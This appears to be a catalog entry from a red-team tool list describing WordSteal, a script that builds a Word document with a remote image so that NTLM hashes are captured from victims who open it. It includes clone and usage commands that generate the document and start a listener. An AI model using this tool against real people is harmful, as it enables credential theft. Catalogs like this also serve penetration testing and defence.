---
name: "WordSteal"
url: "https://github.com/0x09AL/WordSteal"
tagline: "Steal NTLM hashes with Microsoft Word"
order: 6
added: 2023-02-08
---

This script will create a Microsoft Word Document with a remote image, allowing for the capture of NTLM hashes from a remote victim endpoint.

Microsoft Word has the ability to include images from remote locations, including a remote image hosted on an attacker controlled SMB server. This gives you the opportunity to listen for, and capture, NTLM hashes that are sent when an authenticated victim opens the Word document and renders the image. 

**Install:** 

```
git clone https://github.com/0x09AL/WordSteal
cd WordSteal
```

**Usage:** 

```bash
# Generate document containing 'test.jpg' and start listener
./main.py 127.0.0.1 test.jpg 1

# Generate document containing 'test.jpg' and do not start listener
./main.py 127.0.0.1 test.jpg 0\n
```

![image](https://user-images.githubusercontent.com/100603074/217653886-09bf9eba-a117-47b9-99b4-12fb2d73ef44.png)

*Image used from https://pentestit.com/wordsteal-steal-ntlm-hashes-remotely/*
